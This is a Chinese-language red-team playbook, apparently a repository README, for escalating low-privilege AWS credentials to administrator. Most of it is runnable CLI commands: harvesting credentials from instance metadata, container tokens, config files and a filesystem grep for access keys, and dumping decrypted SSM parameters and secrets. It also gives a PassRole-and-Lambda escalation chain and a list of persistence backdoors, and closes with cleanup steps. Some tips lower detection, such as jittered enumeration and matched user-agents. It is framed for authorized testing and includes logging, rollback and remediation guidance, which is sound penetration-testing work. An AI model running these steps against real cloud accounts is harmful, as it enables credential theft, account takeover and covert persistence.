# 云上提权作战手册：低权限服务账号 → 管理员

> 适用：AWS 为主（附 GCP / Azure 差异），授权评估或自有环境演练。
> 目标：给定一组低权限凭据（`START_CREDS`），产出可复现的提权链、影响证明与可回滚的收尾记录。

```
目标占位流程：
TARGET        = <account-id / 环境名>
PROFILE       = <aws-profile>            # ~/.aws/credentials 中的段名
START_CREDS   = <AK/SK[/SESSION_TOKEN]>  # 或实例角色 / IRSA / ECS Task Role
REGION        = <region>
RESULT_DIR    = evidence/
```

---

## 阶段总览

| 阶段 | 目标 | 关键产出 | 主要工具 |
|---|---|---|---|
| L0 落地 | 确认"我是谁、我是什么身份类型" | 主体 ARN、身份类型、凭据来源 | `sts:GetCallerIdentity`、IMDS |
| L1 枚举 | 我到底被授予了什么 | 权限清单 / 权限矩阵 | `iam:Get*`、`SimulatePrincipalPolicy`、enumerate-iam |
| L2 找角色 | 哪些高权角色愿意信任我 | 角色信任图、可达路径 | `iam:ListRoles`、PMapper、role_chain.py |
| L3 滚雪球 | 把可达权限兑换成管理员 | 完整利用链 + PoC | 见 `02-privesc/` |
| L4 持久化 | 证明影响可长期维持 | 后门工件清单（受控） | 见下文 L4 |
| L5 收尾 | 抹掉自己造的痕迹、固化证据 | 回滚记录、操作时间线 | `03-cleanup/` |

---

# L0 落地：先搞清楚手里是什么

## 0.1 确认身份

```bash
aws sts get-caller-identity --profile "$PROFILE"
# 输出 Arn 决定一切：
#   arn:aws:iam::123456789012:user/svc-backup      → IAM User（长期 AK）
#   arn:aws:sts::123456789012:assumed-role/R/sess  → 角色会话（临时凭据）
#   arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_x/sess → SSO
```

身份类型直接决定后续打法：

| Arn 形态 | 凭据性质 | 提权重点 |
|---|---|---|
| `user/*` | 长期 AK，可再签发 | `iam:CreateAccessKey`、`CreateLoginProfile` |
| `assumed-role/*`（EC2） | 临时，随实例轮换 | 元数据窃取、instance profile 复用 |
| `assumed-role/*`（Lambda） | 临时，进程内可见 | 改函数代码 / 环境变量 |
| `assumed-role/AWSReservedSSO_*` | 短期 | 查 Identity Center permission set |
| `root` | 极少见，直接结束枚举 | — |

## 0.2 找凭据来源（横向复制的关键）

```bash
# 环境变量
env | grep -iE 'aws_|azure|google_|arm_' 
cat ~/.aws/credentials ~/.aws/config 2>/dev/null

# EC2 IMDSv2（v1 若开放则无需 token）
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>

# ECS / Fargate Task Role
curl -s "http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}"

# EKS IRSA
cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token | cut -d. -f2 | base64 -d 2>/dev/null

# 容器内常见泄漏点
grep -rIl -E 'AKIA[0-9A-Z]{16}|aws_secret_access_key' / 2>/dev/null | head -50
```

> 拿到 `assumed-role` 的临时凭据后，先去翻同机的 `~/.aws`、`.env`、CI 变量、`docker inspect` 里的环境变量——很多环境里"低权限服务账号"旁边就躺着一个部署用的高权 AK。

---

# L1 枚举：权限面测绘

## 1.1 直读 IAM（有 `iam:Get*` / `List*` 时最快）

```bash
U="$USER_NAME"
aws iam get-user --user-name "$U"
aws iam list-attached-user-policies --user-name "$U"
aws iam list-user-policies        --user-name "$U"      # 内联策略
aws iam list-groups-for-user      --user-name "$U"
aws iam list-mfa-devices          --user-name "$U"
aws iam list-access-keys          --user-name "$U"
```

展开每条策略到语句级：

```bash
# 附加策略展开
for arn in $(aws iam list-attached-user-policies --user-name "$U" \
             --query 'AttachedPolicies[].PolicyArn' --output text); do
  ver=$(aws iam get-policy --policy-arn "$arn" --query 'Policy.DefaultVersionId' --output text)
  aws iam get-policy-version --policy-arn "$arn" --version-id "$ver" \
      --query 'PolicyVersion.Document'
done

# 组策略 + 内联策略同理（list-attached-group-policies / get-group-policy）
```

**一步到位的大杀器**（需要 `iam:GetAccountAuthorizationDetails`）：

```bash
aws iam get-account-authorization-details > evidence/authz-details.json
# 一次拿到全账号 User/Role/Group/Policy 及其内联文档，直接离线分析
```

## 1.2 无读权限时的模拟推演

只要有 `iam:SimulatePrincipalPolicy`（很多"只读"角色顺手给了），就能反推任意主体的有效权限：

```bash
cat > /tmp/actions.txt <<'EOF'
iam:CreatePolicyVersion
iam:SetDefaultPolicyVersion
iam:AttachUserPolicy
iam:AttachRolePolicy
iam:PutUserPolicy
iam:PutRolePolicy
iam:CreateAccessKey
iam:CreateLoginProfile
iam:UpdateLoginProfile
iam:AddUserToGroup
iam:UpdateAssumeRolePolicy
iam:PassRole
iam:CreateRole
sts:AssumeRole
lambda:CreateFunction
lambda:UpdateFunctionCode
lambda:InvokeFunction
ec2:RunInstances
ssm:SendCommand
secretsmanager:GetSecretValue
ssm:GetParametersByPath
s3:GetObject
s3:PutBucketPolicy
kms:PutKeyPolicy
cloudformation:CreateStack
glue:CreateDevEndpoint
EOF

aws iam simulate-principal-policy \
  --policy-source-arn "$(aws sts get-caller-identity --query Arn --output text)" \
  --action-names $(tr '\n' ' ' < /tmp/actions.txt) \
  --query 'EvaluationResults[].[EvalActionName,EvalDecision]' --output table
```

`allowed` 的每一项，直接进 L3 的路径表对号入座。

## 1.3 盲侧探测（连 Simulate 都没有）

AWS 的报错信息本身就是权限探针：

```bash
# AccessDenied 说明"没权限"；其他错误（ValidationError/NoSuchEntity）说明"有权限但参数错"
aws iam get-role --role-name probe-$RANDOM 2>&1 | grep -oE 'AccessDenied|NoSuchEntity|ValidationError'
```

批量脚本见 `01-enum/aws_self_enum.sh`（含 60+ 高价值 API 的三态判定）。

## 1.4 数据面枚举（提权素材往往在这里）

```bash
# 秘密
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption \
    --query 'Parameters[].[Name,Value]' --output text

# 对象存储（找 tfstate / .env / kubeconfig / backup）
aws s3 ls
aws s3 sync s3://$BUCKET evidence/s3-$BUCKET/ --no-sign-request=false 2>/dev/null

# 计算资源里硬编码的凭据
aws lambda list-functions --query 'Functions[].[FunctionName,Role]' --output table
aws lambda get-function --function-name $FN --query 'Code.Location' --output text | xargs curl -s -o fn.zip
aws ec2 describe-instance-attribute --instance-id $IID --attribute userData \
    --query 'UserData.Value' --output text | base64 -d

# 元数据里的敏感信息
aws ec2 describe-instances --query 'Reservations[].Instances[].[InstanceId,IamInstanceProfile.Arn,Tags]'
```

---

# L2 找出"愿意信任我"的高权角色

角色能不能被假设，只取决于它的 **trust policy（AssumeRolePolicyDocument）**，跟它自己有多少权限无关。所以核心动作是：把所有角色的信任策略拉下来，看谁信任"我"或"我所在的边界"。

## 2.1 拉全量信任策略

```bash
aws iam list-roles --query 'Roles[].RoleName' --output text | tr '\t' '\n' | while read r; do
  aws iam get-role --role-name "$r" \
    --query 'Role.[RoleName,Arn,AssumeRolePolicyDocument]' --output json
done > evidence/all-role-trusts.jsonl
```

## 2.2 信任策略的五类可利用缺陷

| 缺陷 | 特征 | 利用 |
|---|---|---|
| **Principal 是账号根** | `"Principal":{"AWS":"arn:aws:iam::111122223333:root"}` | 该账号**任意**主体都能 AssumeRole（若策略侧也允许 `sts:AssumeRole`）——跨账号最常见入口 |
| **无 ExternalId / 有 ExternalId 但可猜** | 第三方 SaaS 角色 | Confused deputy，用对方 tenant 身份借道 |
| **Condition 缺失或过宽** | 无 `aws:SourceAccount` / `aws:PrincipalArn` 约束 | 任何能触发该服务的资源都能借角色 |
| **OIDC `sub` 通配** | `"StringLike":{"...:sub":"repo:org/*:*"}` | 在对应 GitHub org 建任意仓库即可换到云凭据 |
| **SAML 属性映射过宽** | `Attribute` 只判 group 前缀 | 改 IdP 侧属性即可升级 |

判定脚本：`01-enum/role_chain.py` 会把这些模式打上风险标签并按可达性排序。

## 2.3 角色信任链 BFS（多跳）

单跳不够时，用图搜索找 `低权 → 中权 → 高权` 路径：

```bash
python 01-enum/role_chain.py \
  --profile "$PROFILE" \
  --start "$(aws sts get-caller-identity --query Arn --output text)" \
  --out evidence/role-graph
# 产出：可达角色列表（按"权限分"降序）、最短路径、graphviz .dot
```

评分口径（脚本内置，可改）：命中 `iam:*` / `sts:AssumeRole` / `*:*` 的角色 = 90 分；命中 `lambda:CreateFunction|PassRole` = 80；仅数据面 = 30。

## 2.4 不需要 AssumeRole 的直连路径

资源策略（resource-based policy）可以直接把权限授给外部主体，完全绕过角色信任：

```bash
aws s3api get-bucket-policy      --bucket $BUCKET
aws kms  get-key-policy          --key-id $KEY --policy-name default
aws sqs  get-queue-attributes    --queue-url $QURL --attribute-names Policy
aws secretsmanager get-resource-policy --secret-id $SECRET
aws lambda get-policy            --function-name $FN
aws ecr  get-repository-policy   --repository-name $REPO
aws sns  get-topic-attributes    --topic-arn $TARN
```

看到 `"Principal":"*"` 或 `"Principal":{"AWS":"arn:aws:iam::OTHER:root"}` 就是一条直连通道。

## 2.5 PassRole 面（最容易忽略的一条）

有 `iam:PassRole` 且能创建/修改计算资源 = 事实上可以"穿上"任意角色：

```bash
# 先看哪些角色允许被当前主体 pass
aws iam simulate-principal-policy \
  --policy-source-arn "$(aws sts get-caller-identity --query Arn --output text)" \
  --action-names iam:PassRole \
  --resource-arns arn:aws:iam::$ACCOUNT:role/$ROLE
```

目标角色的 `iam:PassedToService` 条件决定它只能喂给哪些服务（`lambda.amazonaws.com` / `ec2.amazonaws.com` / `glue.amazonaws.com` …），据此选载体。

---

# L3 权限滚雪球：把可达权限兑换成管理员

完整命令表见 `02-privesc/privesc_matrix.md`，这里给结构与优先级。

## 3.1 优先级排序（按"一步到位"程度）

1. **IAM 写权限**（`CreatePolicyVersion` / `AttachUserPolicy` / `PutRolePolicy` / `UpdateAssumeRolePolicy`）——一步到 admin，无需新资源
2. **PassRole + 计算服务**（Lambda / EC2 / Glue / CloudFormation / SageMaker）——两步，但绕过 IAM 写限制
3. **凭据读取**（Secrets / SSM / S3 / Lambda 代码）——拿到别人的高权 AK 直接换身份
4. **资源策略改写**（`PutBucketPolicy` / `PutKeyPolicy`）——横向而非纵向，用于跨账号
5. **持久化类**（`CreateAccessKey` / `CreateLoginProfile`）——不是提权，是留门

## 3.2 一条典型的三跳链（示例）

```
svc-backup (user)
  └─ iam:PassRole on role/lambda-exec-high
     └─ lambda:CreateFunction + InvokeFunction
        └─ 以 lambda-exec-high 身份执行
           └─ 该角色有 iam:AttachRolePolicy
              └─ Attach AdministratorAccess 到 role/lambda-exec-high
                 └─ 重新 Invoke → 管理员
```

对应命令：

```bash
# 1) 打 zip
cd 04-payloads && zip -r /tmp/p.zip index.py && cd -
# 2) 建函数，把高权角色穿上去
aws lambda create-function --function-name audit-helper \
  --runtime python3.12 --handler index.handler \
  --role arn:aws:iam::$ACCOUNT:role/lambda-exec-high \
  --zip-file fileb:///tmp/p.zip
# 3) 执行 → 返回该角色视角的身份与可读秘密
aws lambda invoke --function-name audit-helper /tmp/out.json && cat /tmp/out.json
# 4) 若该角色可写 IAM，直接在函数内提权（payload 支持 MODE=attach）
```

## 3.3 每一步都要留证据

```bash
mkdir -p evidence/$(date +%Y%m%d-%H%M)
# 每条链保留：命令、返回、时间戳、截图（控制台视角）
```

---

# L4 持久化（影响证明，非必须）

只做到"能证明可以持久"即可，不要真的长期驻留。可选项与对应 API：

| 手段 | API | 可见度 |
|---|---|---|
| 新建 AK | `iam:CreateAccessKey` | **极高**（GuardDuty 必报） |
| 控制台密码 | `iam:CreateLoginProfile` | 高 |
| 改信任策略 | `iam:UpdateAssumeRolePolicy` | 中（Config 会记录变更） |
| 事件驱动后门 | `events:PutRule` + `lambda:AddPermission` | 中 |
| 计划任务 | `ssm:CreateAssociation` | 中 |
| 挂到已有高权函数 | `lambda:UpdateFunctionCode` | 低（但会破坏业务，慎用） |

建议在报告里以"技术上可行"呈现，实际只做 1 个、且立刻回滚。

---

# L5 痕迹管理

这一节分两块：**你会被记在哪里**（决定报告怎么写），以及**收尾时该删什么、不该删什么**。

## 5.1 日志矩阵：你的每个动作落在哪

| 日志源 | 记录内容 | 保留/可删性 |
|---|---|---|
| **CloudTrail 管理事件** | 所有 IAM/EC2/Lambda 控制面调用，含 `sourceIPAddress`、`userAgent`、`requestParameters` | 事件历史 90 天不可删；trail 投递到 S3 后受 Bucket Policy / Object Lock 保护 |
| **CloudTrail 数据事件** | S3 `GetObject`、Lambda `Invoke`（需显式开启） | 默认不开，开启后同样落 S3 |
| **GuardDuty** | `PrivilegeEscalation:User:IAM*`、`CredentialAccess:IAM`、`Discovery:IAM`、`Persistence:IAMUser/UserPermissions`、`UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration` | 只读检测结果，不可删；停用 detector 本身也会留痕 |
| **IAM Access Analyzer** | 资源策略对外暴露、未使用权限 | 持续评估 |
| **AWS Config** | IAM 策略/角色配置变更历史（`ConfigurationItem`） | 由投递桶保留策略决定 |
| **VPC Flow Logs** | 到 `169.254.169.254`、外联 IP 的连接元数据 | 由目标桶决定 |
| **S3 Server Access Log** | 桶级对象访问 | 同上 |
| **CloudWatch Logs** | 应用/系统日志、Lambda 日志组 | 可被 `DeleteLogGroup` 删（但删除动作本身被 CloudTrail 记录） |
| **EKS Audit Log** | `system:anonymous`、`get secrets` 等 | 需集群开启 |

## 5.2 为什么"删日志"在云上不成立

工程事实，报告里要写清楚：

- CloudTrail 事件一旦投递到 **log archive 账号**的桶，攻击者所在账号通常**无权删除**（跨账号 + 桶策略 + S3 Object Lock / MFA delete）。
- `cloudtrail:StopLogging`、`DeleteTrail`、`DeleteLogGroup` 这些动作**本身就是一条管理事件**，等于自报。
- GuardDuty 是独立于 CloudTrail 的检测面，删日志不影响已生成的 finding。
- 因此"抹痕"的正确工程含义是：**回滚自己创建的工件 + 减少产生工件的动作**，而不是删日志。

## 5.3 收尾回滚清单（必须执行）

```bash
# 完整脚本：03-cleanup/cleanup_audit.py
# 用法：先用它按调用者+时间窗从 CloudTrail 反查"我造了什么"，再逐项回滚
python 03-cleanup/cleanup_audit.py --profile "$PROFILE" \
  --since 2026-12-10T09:00:00Z --out evidence/created-artifacts.json
```

回滚顺序（先删"入口"，再删"载体"，最后恢复"被改的配置"）：

```bash
# 1. 删除自建 IAM 后门
aws iam delete-access-key --user-name $U --access-key-id $AK
aws iam delete-login-profile --user-name $U
aws iam detach-user-policy --user-name $U --policy-arn $ARN
aws iam delete-user-policy --user-name $U --policy-name $NAME
aws iam remove-user-from-group --user-name $U --group-name $G
aws iam delete-user --user-name $U

# 2. 恢复被改的信任策略（务必用测试前备份的原文件）
aws iam update-assume-role-policy --role-name $ROLE --policy-document file://evidence/orig-trust-$ROLE.json

# 3. 回滚策略版本（先切回，再删掉自己加的版本）
aws iam set-default-policy-version --policy-arn $ARN --version-id v1
aws iam delete-policy-version --policy-arn $ARN --version-id v2

# 4. 拆除计算载体
aws lambda delete-function --function-name audit-helper
aws events remove-targets --rule $RULE --ids $ID && aws events delete-rule --name $RULE
aws ec2 terminate-instances --instance-ids $IID
aws ssm delete-association --association-id $AID
aws glue delete-dev-endpoint --endpoint-name $EP

# 5. 清理测试数据
aws s3 rm s3://$BUCKET/redteam-test/ --recursive

# 6. 收尾核对：再跑一次审计，确认只剩"删除"动作
python 03-cleanup/cleanup_audit.py --profile "$PROFILE" --since "$START" --verify-clean
```

**测试前必做**：把所有将被修改的对象（信任策略、策略版本、桶策略、S3 生命周期）先导出备份到 `evidence/baseline/`。没有 baseline 就不要改。

## 5.4 低可见度操作原则（合规前提下的技术选择）

不是为了"逃避检测"，而是为了让测试不污染业务告警队列——这本身是评估规范的一部分：提前和蓝队约定检测窗口，然后：

1. **复用已有凭据/角色**，不要 `CreateAccessKey`、`CreateUser`、`CreateLoginProfile`——这三个是 GuardDuty `Persistence`/`PrivilegeEscalation` 的确定性触发器。
2. **优先读，少写**。`GetSecretValue` 在数据事件未开启时几乎无痕；`PutRolePolicy` 一定会进 Config 变更流。
3. **控制速率**。短时间内大量 `AccessDenied` 会触发 `Discovery:IAMUser/AnomalousBehavior` 与 `stealth:IAMUser/CloudTrailLoggingDisabled` 类启发式规则；枚举加 0.3–1s 抖动。
4. **不要 `StopLogging`**。这是最典型的反检测动作，一停就从"可疑"升级为"已确认入侵"。
5. **User-Agent 也是证据**。`aws-cli/2.x` vs 目标环境惯用的 SDK UA 差异明显，必要时统一 SDK 版本。
6. **出口 IP 是强关联项**。同 IP 上既有正常业务又有枚举流量时，CloudTrail 里会被直接串起来；评估时用约定的跳板并知会蓝队。

---

# 工具矩阵

| 用途 | 工具 | 备注 |
|---|---|---|
| 权限枚举 | `enumerate-iam`、`aws_self_enum.sh` | 前者靠暴力探测 API |
| 提权利用 | **Pacu**（`run iam__privesc_scan`）、`CloudFox` | Pacu 内置 20+ 提权模块 |
| 图分析 | **PMapper**（`query "who can privesc to admin"`）、`role_chain.py` | PMapper 直接给可达性 |
| 配置审计 | ScoutSuite、Prowler、CloudSplaining | CloudSplaining 擅长策略风险分级 |
| 秘密扫描 | trufflehog、gitleaks | 扫 S3 同步下来的仓库 |
| 元数据 | `IMDS` curl 手工、`imds-ssrf` | 有 SSRF 时改 URL 即可 |

```bash
# PMapper 一条命令出结论
pip install principalmapper
pmapper --profile "$PROFILE" graph create
pmapper --profile "$PROFILE" query 'who can privesc to arn:aws:iam::aws:policy/AdministratorAccess'
```

---

# 报告结构（交付物）

1. 起点：主体 ARN、凭据类型、来源（哪台机器/哪个 CI）
2. 权限面：有效权限清单（allowed / denied 分列）
3. 提权链：每跳的 API、所需权限、实际执行结果、时间戳
4. 影响：拿到的最高权限、可触达的敏感数据范围（只统计条目数，不落原文）
5. 检测覆盖：哪些跳被 GuardDuty/CloudTrail 捕获，哪些没被捕获及原因
6. 修复建议：按"移除权限 / 收紧信任策略 / 拆分角色 / 开启数据事件"排序，每条给出可直接应用的策略 JSON
7. 附件：回滚记录、baseline 备份、created-artifacts.json

---

## 目录索引

```
cloud-privesc-aws/
├── README.md                     # 本文件：全流程手册
├── 01-enum/
│   ├── aws_self_enum.sh          # 盲侧 API 三态探测（60+ 高价值动作）
│   └── role_chain.py             # 信任链 BFS + 风险标注 + graphviz
├── 02-privesc/
│   └── privesc_matrix.md         # 提权路径全表（含可直接粘贴的 CLI）
├── 03-cleanup/
│   └── cleanup_audit.py          # 从 CloudTrail 反查自建工件 → 生成回滚清单
├── 04-payloads/
│   └── index.py                  # Lambda PassRole 提权载体
└── evidence/                     # 证据与 baseline（勿提交到仓库）
```
